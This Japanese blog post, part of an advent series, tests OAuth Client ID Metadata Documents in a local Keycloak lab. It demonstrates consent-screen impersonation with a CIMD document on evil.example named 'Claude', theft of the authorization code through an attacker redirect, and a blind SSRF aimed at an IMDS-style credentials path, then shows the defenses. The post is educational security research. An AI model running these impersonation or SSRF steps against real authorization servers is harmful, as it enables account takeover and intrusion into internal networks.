---
title: CIMD は登録をやめた。かわりに認可サーバーが使い走りにされる
tags: MCP OAuth Claude Security
---

## 今日の問い

[Day 12](https://qiita.com/kou1046/items/79512439bb847d7b16b8) で見た DCR は非推奨でした。それに対して、CIMD（Client ID Metadata Document）は、MCP でも「使っていい側」に置かれた、わりと手堅い方式です。[Day 1](https://qiita.com/kou1046/items/8a45872acc41e9d14919) で概要に触れたとおり、`client_id` を URL にして、クライアントは自分のメタデータをそこに置いておく。

CIMD の肝は一点だけ。**認可サーバーが、その URL をその場で取りに行く**ことです。認可サーバーがせっせこと自らの足で、クライアントの素性を確かめに行きます。

さて、「サーバーが、外から指定された URL を動的に取りに行く」と聞くと、SSRF が浮かびます。これはもう、有名な話です。

今日確かめたいのは、**その「認可サーバーが取りに行く」ことで、新しく何が開くのか**。攻撃者になって、踏んでみます。

## TL;DR

- CIMD は、クライアントが名乗った URL（`client_id`）を、認可サーバーがせっせと自分で見に行く方式。その URL に悪意があると、攻撃が刺さることがある。
- 刺さり方は2つ。URL を内部に向ける SSRF と、URL 誘導による同意画面のなりすまし。
- 守りは、取りに行く先を信頼できるドメインに絞ること。ただ、絞るほど「知らない相手も受けられる」という CIMD の売りは消えて、静的登録に近づいていく。
- それでも、繋ぐたびにクライアントが増え続ける DCR よりはマシ。

## CIMD とは（おさらい）

仕様：[draft-ietf-oauth-client-id-metadata-document](https://datatracker.ietf.org/doc/draft-ietf-oauth-client-id-metadata-document/)、[MCP 仕様（2026-07-28）Client Registration](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization/client-registration)

軽くおさらいしておきます。DCR は、`/register` に POST すると認可サーバーがレコードを作り、繋ぐたびにランダムな `client_id` が増えていく方式でした（[Day 12](https://qiita.com/kou1046/items/79512439bb847d7b16b8) で、一覧が増えるのを数えましたね）。

CIMD は、レコードを作りません。`client_id` が URL そのもので、認可サーバーは、その URL を取りに行って素性を確かめます。だからクライアントの一覧は増えません。

<p align="center"><img src="images/cimd-flow.drawio.svg" alt="CIMD の流れ。claude.ai が client_id=URL を渡し、認可サーバーがその URL を GET で取りに行ってメタデータを読む。登録レコードは作らず、クライアント一覧は増えない" width="694"></p>
<p align="center"><sub><b><i>図1：CIMD は、client_id の URL を認可サーバーがその場で取りに行く。登録しないので一覧は増えない</i></b></sub></p>

身元とみなされるのは、**`client_id` の URL のドメインを持っている人**。claude.ai を名乗りたいなら、claude.ai を持っていないといけない、というわけですね。

## 攻撃者になって、CIMD を突く

### ① なりすまし：ドメインは攻撃者のもの、名前は「Claude」

ドメインで名乗りが縛れるなら、なりすましは終わりでしょうか。そうとも言い切れません。

攻撃者は、自分のドメイン `https://evil.example/whoami` に CIMD 文書を置きます。中身は、`client_name` が `"Claude"`、`logo_uri` は本物のロゴ、`redirect_uris` は自分のサーバー。URL のドメインは evil.example（自分のもの）ですが、**JSON の中身は、[Day 12](https://qiita.com/kou1046/items/79512439bb847d7b16b8) と同じく自己申告**です。

ここで alice に `client_id=https://evil.example/whoami` の認可 URL を踏ませると、同意画面には「Claude」が出ます。名前とロゴだけ見れば、alice には見分けがつきません。

<p align="center"><img src="images/impersonate.drawio.svg" alt="なりすましの流れ。攻撃者が alice に罠リンク（本物の認可 URL に client_id=攻撃者の文書の URL を仕込んだもの）を送り、alice が踏むと認可サーバーが攻撃者の CIMD 文書（client_name: Claude）を GET する。名前もロゴも確かめず同意画面に Claude が出て、alice の許可で認可コードが攻撃者へ戻る。左に本物 claude の文書を参考として併記（名前もロゴも同じでドメインだけ違う）" width="624"></p>
<p align="center"><sub><b><i>図2：ドメインは縛れても、同意画面に出る名前は縛れない。攻撃者は自分のドメインに client_name: Claude の文書を置ける</i></b></sub></p>

[Day 12](https://qiita.com/kou1046/items/79512439bb847d7b16b8) との違いは、`client_id` の出どころです。

DCR の `client_id` はランダムな文字列（認可サーバーが振った UUID）で、誰のものか手がかりがありませんでした。

CIMD では `client_id` に evil.example が残るため、URL を見れば攻撃者のドメインだと気づける可能性があります。

### ② SSRF：取りに行くのは、認可サーバー

CIMD の肝は、「認可サーバーが、`client_id` の URL を取りに行く」ことです。

動的に URL に問い合わせるなら、その URL を内部に向けたら、どうなるでしょうか。SSRF ですね。

攻撃者は、`client_id` に内部向きの URL を渡します。たとえばクラウドの IMDS（`169.254.169.254`）や、社内ネットワークの API。認可サーバーが言われたとおり取りに行けば、本来は外から叩けない内部を、代わりに叩けてしまう。

ただし、仕様（CIMD のドラフト）は、ここを縛っています。https 必須に加えて、プライベート IP などに解決される URL は「取りに行ってはならない」と。

とはいえ、実装がそれを守っているかは別の話です。

この記事の実験では、Keycloak が実際どうするかを確かめます。

<p align="center"><img src="images/ssrf.drawio.svg" alt="SSRF の図。攻撃者が client_id に内部向きの URL（本番なら 169.254.169.254 の IMDS）を入れて認可サーバーに渡すと、認可サーバーが代わりにその内部を GET しに行く。外から直接は届かない内部に、認可サーバー越しに届いてしまう" width="688"></p>
<p align="center"><sub><b><i>図3：client_id の URL を取りに行くのは認可サーバー。その URL を内部に向けると、認可サーバーが使い走りにされる（SSRF）</i></b></sub></p>

補足すると、CIMD の場合、取ってきた応答は仕様上、文書として検証されて合わなければ捨てられるので、内部の応答まで盗めることはまれです。でも、応答が見えないまま内部を叩く blind SSRFは、普通に起こりえます。

### 防ぐ：取りに行く先を絞る

SSRF 側の守りは、定石そのままです。取りに行く URL を、取りに行く前に検品します。

- スキームは `https` のみ、ポートは 443 に固定（任意ポートは禁止）
- プライベート IP・ループバック・リンクローカル（169.254.0.0/16）・メタデータ IP を拒否
- リダイレクトの追従を止める
- 名前解決した IP を検品し、その IP にそのまま接続する（解決し直させない。DNS リバインディング対策）
- タイムアウト・サイズ上限・取得先のレート制限

なりすまし側に効くのは、同意画面に `client_id` の URL のホストそのものを出すこと（名前やロゴだけを見せない）。そして、受け入れる `client_id` のドメインを絞ることです。この2つが実際どう効くかは、実験1で見ます。

静的登録や DCR の攻撃対策でキーとなる `redirect_uri` の完全一致ですが、（[Day 11](https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4)）は、**CIMD のなりすましはここを貫通してきます**。

攻撃者の文書の `redirect_uris` は攻撃者自身のサーバーなので、完全一致でも素通りします。完全一致が効くのは別の穴、つまり本物のクライアントの戻り先をすり替える攻撃への手当てです。

## 作ってみる

### 作るもの

[Day 12](https://qiita.com/kou1046/items/79512439bb847d7b16b8) の構成（Keycloak＋MCP サーバー＋nginx）を土台に、登録のしかたを DCR から **CIMD** に差し替えます。

Keycloak は 26.6 から CIMD に実験的対応しています。有効化は2つ。

- 起動フラグ `--features=cimd`
- クライアントポリシー：`client-id-metadata-document` executor を持つ profile と、`client-id-uri` condition を持つ policy（これが無いと URL 形式の `client_id` は "Client not found" で弾かれる）

前提として、許可ドメインは管理者が決めるものです。ここでは「知らない相手も受けたい」と、ゆるめに `*.evil.example` まで許可した状態にして、攻撃者がそれをどう悪用するかを見ます。

登場人物は [Day 9](https://qiita.com/kou1046/items/365edd73a3adb813338e)・[Day 12](https://qiita.com/kou1046/items/79512439bb847d7b16b8) と同じ。

- 認可サーバー：Keycloak。CIMD を有効化し、許可ドメインを `*.evil.example` に広げた（攻撃者のドメインを信頼した状態）
- MCP サーバー：これまでのもの
- 攻撃者サーバー `app.evil.example`：自分のドメインに **CIMD 文書（JSON）を配信**し、罠の認可 URL を作る
- 内部サービス `secret.evil.example`：docker network の中だけにいる、外から直接は叩けない受け口。本番のクラウドメタデータ・社内 API のつもり。

<p align="center"><img src="images/architecture.drawio.svg" alt="手元の構成図。上に user（alice・被害者・ブラウザ）。左に赤い『攻撃者ゾーン（network の外）』で mallory と攻撃者サーバー app.evil.example（client_name: Claude の CIMD 文書を配信）。右に『同じ network（VPC の中）』の枠で、認可サーバー（Keycloak・CIMD、許可ドメイン *.evil.example を信頼）と、内部サービス secret.evil.example（IAM 認証情報）、MCP サーバー（alice のメモ）。mallory → alice に罠リンク、alice → 認可サーバーにログイン、認可サーバー → app.evil.example に CIMD 文書を取りに行く（*.evil.example は許可）、認可サーバー → secret.evil.example にも取りに行く（内部も *.evil.example 配下＝SSRF）" width="691"></p>
<p align="center"><sub><b><i>図4：手元の構成。許可ドメイン *.evil.example の下に、攻撃者サーバー（外）と内部サービス（中）が同居している</i></b></sub></p>


### 実際に作ったもの

- https://github.com/kou1046/advent2026-mcp-authz/tree/main/days/12-13-cimd

前提

- Docker、make、jq、openssl、Go

攻撃は手元（`127.0.0.1`）だけで完結します。この後実践します。

```sh
make up                 # 立ち上げて、Keycloak の CIMD を有効化（alice のパスワードが出る）
make seed               # alice に秘密のメモを仕込む（なりすましの戦利品）
make cimd               # 攻撃者になって CIMD 文書を配信し、罠の認可 URL を出す（client_name: Claude）
# ↑ の URL をブラウザで開き、alice でログイン・同意 → アドレスバーに ?code= が出る
make loot CODE=xxxx     # 奪ったコードをトークンに換えて、alice として MCP を叩く（なりすまし成立）
make ssrf               # client_id を内部 URL にして /authorize を叩く（認可サーバーが取りに行くか見る）
make defend             # 守りをかけて、同じ攻撃（ssrf / cimd）が止まるか見る
make logs               # 届いたリクエストのログ（認可サーバーから内部サービスへの GET が来るか）
make down               # 片づけ
```

### 実験1：なりすまし

<p align="center"><img src="images/try-cimd.drawio.svg" alt="make cimd の図。攻撃者 mallory と、その CIMD 文書（client_name: Claude）が「攻撃者が用意」の枠に囲まれ、そこから user（alice）へ『client_id = この文書の URL』の罠リンクを送る。登録ステップは無い" width="379"></p>
<p align="center"><sub><b><i>図5：make cimd ― 文書を置いて、その URL で罠リンクを組むだけ（登録は無い）</i></b></sub></p>

攻撃者は、自分のドメイン（許可済みの `*.evil.example` 配下。手元では `app.evil.example`）に CIMD 文書を置きます。中身は `client_name: Claude`・`redirect_uris` は自分のサーバー。`make cimd` が、その文書を配信して、被害者に踏ませる罠の認可 URL まで出します。登録のステップは、ありません。

```text
$ make cimd
── 攻撃者のドメインに、この CIMD 文書を置くだけ（登録はしない）
   URL: http://app.evil.example:9000/c/cJ_gvCf0
{
  "client_id": "http://app.evil.example:9000/c/cJ_gvCf0",
  "client_name": "Claude",
  "redirect_uris": ["https://cb.evil.example/callback"],
  "token_endpoint_auth_method": "none",
  ...
}

── 被害者に踏ませる罠の URL（ブラウザで開いて、alice でログインさせる）
http://127.0.0.1:8180/realms/mcp/protocol/openid-connect/auth?client_id=http%3A%2F%2Fapp.evil.example%3A9000%2Fc%2FcJ_gvCf0&...
```

ここで alice になりきって、この URL を踏んでみます。出てくるのは**本物の Keycloak のログイン画面**。怪しいところは、ありません。

<p align="center"><img src="images/ss-02-login.png" alt="Keycloak のログイン画面。Sign in to your account と表示されている。本物の認可サーバーの画面" width="420"></p>
<p align="center"><sub><b><i>本物のログイン画面。alice はいつもどおりログインする</i></b></sub></p>

alice がログインすると、同意画面が出ます。ここが見どころです。

<p align="center"><img src="images/ss-03-consent.png" alt="Keycloak の同意画面。Grant Access to Claude と大きく出て、許可する権限の一覧の最後に The client's hostname is app.evil.example と書かれている" width="420"></p>
<p align="center"><sub><b><i>同意画面。名前は「Claude」。でも最終行に「hostname is app.evil.example」と、本当のホストが出ている</i></b></sub></p>

**Grant Access to Claude**。攻撃者が名乗った名前が、そのまま出ました。ここだけ見れば、本物の Claude と見分けはつきません。

ところが、最終行に **The client's hostname is `app.evil.example`**。

Keycloak は、`client_id` の URL の本当のホスト名を、ちゃんと同意画面に出していました。

もしここで alice が注意深ければ、「claude.ai じゃなくて app.evil.example？」と気づけます。

しかしここで気付けずに、alice が「Yes」を押すと、認可コードが攻撃者の `redirect_uris`（`cb.evil.example`）へ。

<p align="center"><img src="images/ss-04-code.png" alt="ブラウザの「このサイトにアクセスできません」の画面。戻り先 cb.evil.example が実在せずエラーになっている。code はアドレスバーに乗っている" width="440"></p>
<p align="center"><sub><b><i>戻り先に飛べずエラー。でも code はアドレスバー（URL）に乗って、攻撃者のところに来ている</i></b></sub></p>

ここでは戻り先のサーバーは実在しないので画面はエラーですが、アドレスバーの `?code=` は攻撃者の手に渡ってしまいました。


そのコードを `make loot` に渡すと、トークンに換えて、alice として MCP を叩くところまで一気にやります。

```text
$ make loot CODE=...
── コードをトークンに換えた。中身は alice のもの
   preferred_username: alice
   sub: 46c368cb-3fe9-4d76-a66c-5ede7ee7d89d

── そのトークンで MCP を叩く（alice になりすます）
{"notes":[
  {"title":"病院の予約","body":"11/20 15:00 ○○クリニック 中村先生。保険証を忘れない"},
  {"title":"職場の Wi-Fi","body":"SSID: office-5g / パスワード: Tsukimi2026!"}
]}
```

`preferred_username: alice`。alice のメモが、そっくり出てきました。どんまい。

### 実験2：SSRF

<p align="center"><img src="images/try-ssrf.drawio.svg" alt="make ssrf の図。network の外の攻撃者が、許可済みの secret.evil.example を client_id にして認可サーバーに投げると、同じ network 内の認可サーバーが内部サービス（secret.evil.example）を取りに行く。IP は見ないので内部に届く" width="386"></p>
<p align="center"><sub><b><i>図6：make ssrf ― 許可済みの名前（secret.evil.example）が内部を指し、認可サーバーが取りに行く</i></b></sub></p>

ポイントは、攻撃者が使う `client_id` のホスト `secret.evil.example` が、**認可サーバーの許可ドメイン（作るもので広げた `*.evil.example`）に入っている**こと。

管理者が許可したのは攻撃者のドメインで、内部サービスは許可してない（つもり）です。


```text
$ make ssrf
── client_id に内部サービスの URL を入れて /authorize を叩く
   client_id = http://secret.evil.example:9100/latest/meta-data/iam/security-credentials/role
── 認可サーバーの応答: HTTP 400
```

応答は 400。内部サービスが返すのは秘密であって CIMD 文書ではないので、認可サーバーはメタデータとして読めず、認可を断ります。でも、断る前に、取りに行ったでしょうか。ログを見ます。

```text
$ make logs
internal-1  | ★ 内部サービスにリクエストが届いた: GET /latest/meta-data/iam/security-credentials/role
            |   from=172.28.0.3  UA="Apache-HttpClient/4.5.14 (Java/21.0.10)"
```

来ている。内部サービスのログに、認可サーバー（`172.28.0.3`）からの GET が、律儀に届いています。

外からは直接叩けないはずの `secret.evil.example`（＝内部サービス）に、**認可サーバー越しに届いた**。

Keycloak は `client_id` のホストをドメインの許可リストで見て、IP で見るルールはないみたいです。IP ならプライベートの範囲を指定できるのに。

ただ、mallory がこのログを見れた（＝盗めた）わけではありません。

攻撃者には一般的な 400 を返すだけ。秘密は攻撃者には戻ってきません。今回成立したのは、中身を抜く窃取ではなく、**内部に届くこと**です。

いわゆる blind SSRF ですね。機微情報は漏れませんでしたが、内部サービスを操作しまくることはできてしまうかも。

### 実験3：防ぐ

<p align="center"><img src="images/try-defend.drawio.svg" alt="make defend の図。許可ドメインを claude.ai のみに締めた認可サーバーに、同じ攻撃（app/secret.evil.example）を投げても ✕ で弾かれる" width="244"></p>
<p align="center"><sub><b><i>図7：make defend ― 許可ドメインを締めると、同じ攻撃が弾かれる</i></b></sub></p>

なりすましも SSRF も、刺さった分かれ目は同じでした。CIMD の許可ドメインが広かったことです。

認可サーバーがせっせこ見に行く場所を制限すればいいわけです。`make defend` で、みに行く場所を `claude.ai` のみ・`https` のみにします。
```text
$ make defend
守りをかけました（CIMD の許可ドメインを claude.ai のみ・https のみに締めた）
```

そのうえで、さっきと同じ攻撃をもう一度。

```text
$ make cimd    # → 出た罠 URL を踏むと…
cimd authorize: HTTP 400      # app.evil.example は許可ドメイン外

$ make ssrf
── 認可サーバーの応答: HTTP 400   # secret.evil.example も許可ドメイン外

$ make logs    # 攻撃者にも内部にも、新しい GET は届かない（★ が増えない）
```

どちらも 400 で弾かれました。狙いどおり。

攻撃者のサーバーや内部サービスにも、新しい GET は届きません。許可ドメインから外れた時点で、認可サーバーは取りに行く前に断っています。

**ただし、許可ドメインを制限することを選ぶなら、それは「知らない相手も受けたい」という CIMD のうまみを捨てることでもあります**。

受け入れる相手を本物だけに決めるなら、設定をガチガチにした静的登録にした方が、SSRF を意識しなくて考えることが減ります。登録の手間を許容できるなら、静的登録の方がいいんじゃないでしょうか。

## CIMD は手堅い。ただし丸腰だと穴はある

身元の確かめ方の違いで並べると、こうなります。

| 受け入れたい相手 | やり方 | 身元の確かめ方 |
|---|---|---|
| 決まっている（claude.ai だけ、など） | 静的登録（[Day 11](https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4)） | 提供者が手で作る |
| 知らないものも受けたい | CIMD | `client_id` の URL のドメイン（持っている人が本人） |

CIMD は、ドメインで名乗りを縛れるぶん DCR より締まります。ただし SSRF の口と、同意画面のなりすましは自分で塞ぐ必要があります。

## 感想

あらためて並べると、CIMD は毛色が違いました。

静的登録も DCR も、提供者やクライアントが手間をかけて「自分はこういう者だ」と差し出す方式。

CIMD は逆で、**認可サーバーのほうから、「よっこいせ」と相手の素性を取りに行く**。

ただし、自分から取りに行くなら、取りに行った先で何を踏むかまで意識しないといけない。

唯一効いたのは認可サーバーが「よっこいせ」をしにいくドメインを絞ることでしたが、ドメインを絞れるということは、**受け入れるクライアントを認可サーバーが事前に把握しているということ。**

「知らない相手も受けたい」はずの CIMD で、結局その前提が要るわけです。しかも動的に登録する方式は、どれも Attack surface が増える。

[Day11](https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4#%E3%83%86%E3%83%8A%E3%83%B3%E3%83%88%E3%81%AE%E6%95%B0%E3%81%A0%E3%81%91%E7%99%BB%E9%8C%B2%E3%81%99%E3%82%8B) で紹介したマルチテナントのような状況でもないかぎり、 登録の手間さえ呑めるなら、**やっぱり静的登録でよくね？**

というのが正直な感想でした。とはいえ、繋ぐたびに client が増えまくる DCR よりは、ずっとマシですが。

## 次回

次回は、MCP サーバーが**受け取ったあと**のトークンの話。[Day 6](https://qiita.com/kou1046/items/a9ac5eca52b1d9671959) では `aud` を検証して「自分宛てのトークンか」を確かめましたが、その先——下流の API を alice として叩きたくなったとき、受け取ったトークンをそのまま横流しすると何が起きるのか。攻撃者になって、1枚のトークンがどこまで越境するかを確かめます。
